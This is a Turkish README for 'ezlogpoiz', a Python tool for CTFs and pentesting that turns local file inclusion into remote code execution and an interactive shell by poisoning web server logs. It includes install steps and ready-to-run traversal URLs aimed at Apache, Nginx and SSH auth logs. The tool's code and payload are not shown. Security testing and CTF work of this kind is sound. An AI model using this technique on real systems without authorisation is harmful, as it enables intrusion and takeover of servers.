# EZLOGPOIZ

```
/$$$$$$$$ /$$$$$$$$ /$$        /$$$$$$   /$$$$$$  /$$$$$$$   /$$$$$$  /$$$$$$ /$$$$$$$$
| $$_____/|_____ $$ | $$       /$$__  $$ /$$__  $$| $$__  $$ /$$__  $$|_  $$_/|_____ $$ 
| $$           /$$/ | $$      | $$  \ $$| $$  \__/| $$  \ $$| $$  \ $$  | $$       /$$/ 
| $$$$$       /$$/  | $$      | $$  | $$| $$ /$$$$| $$$$$$$/| $$  | $$  | $$      /$$/  
| $$__/      /$$/   | $$      | $$  | $$| $$|_  $$| $$____/ | $$  | $$  | $$     /$$/   
| $$        /$$/    | $$      | $$  | $$| $$  \ $$| $$      | $$  | $$  | $$    /$$/    
| $$$$$$$$ /$$$$$$$$| $$$$$$$$|  $$$$$$/|  $$$$$$/| $$      |  $$$$$$/ /$$$$$$ /$$$$$$$$
|________/|________/|________/ \______/  \______/ |__/       \______/ |______/|________/
```

**LFI Log Poisoning Tool** — CTF & Pentest için yazılmış Python scripti.

---

## Ne Yapar?

LFI (Local File Inclusion) açığı olan hedeflerde log poisoning yöntemiyle RCE (Remote Code Execution) elde eder ve interaktif shell açar.

**Nasıl çalışır:**
1. User-Agent'a PHP payload yazar (poison)
2. LFI ile log dosyasını include ettirir (trigger)
3. Komut çıktısını temiz şekilde gösterir (shell)

---

## Kurulum

```bash
git clone https://github.com/BatuhanBaskurt/ezlogpoiz
cd ezlogpoiz
pip install -r requirements.txt
```

---

## Kullanım

```bash
python3 ezlogpoiz.py --url "http://hedef.com/index.php?page=../../../var/log/apache2/access.log"
```

**Tüm seçenekler:**

| Parametre | Açıklama | Örnek |
|-----------|----------|-------|
| `--url` | LFI URL'i (zorunlu) | `--url "http://hedef.com?page=../../../var/log/apache2/access.log"` |
| `-u` | Kullanıcı adı (Basic Auth) | `-u admin` |
| `-p` | Şifre (Basic Auth) | `-p admin` |
| `-c` | Cookie | `-c "PHPSESSID=abc123"` |

**Örnekler:**

```bash
# Basit kullanım
python3 ezlogpoiz.py --url "http://10.10.10.10/index.php?page=../../../var/log/apache2/access.log"

# Basic Auth ile
python3 ezlogpoiz.py --url "http://10.10.10.10/index.php?page=../../../var/log/apache2/access.log" -u admin -p admin

# Cookie ile
python3 ezlogpoiz.py --url "http://10.10.10.10/index.php?page=../../../var/log/apache2/access.log" -c "PHPSESSID=abc123"

# Nginx log
python3 ezlogpoiz.py --url "http://10.10.10.10/index.php?page=../../../var/log/nginx/access.log"

# SSH auth log
python3 ezlogpoiz.py --url "http://10.10.10.10/index.php?page=../../../var/log/auth.log"
```

---

## Gereksinimler

- Python 3.x
- requests

```bash
pip install requests
```

---

## Yasal Uyarı

Bu araç yalnızca **CTF yarışmaları** ve **yetkili pentest** çalışmaları için geliştirilmiştir. İzinsiz sistemlerde kullanmak yasadışıdır. Geliştirici hiçbir sorumluluk kabul etmez.

---

## Lisans

MIT License — Copyright (c) 2026 Batuhan Başkurt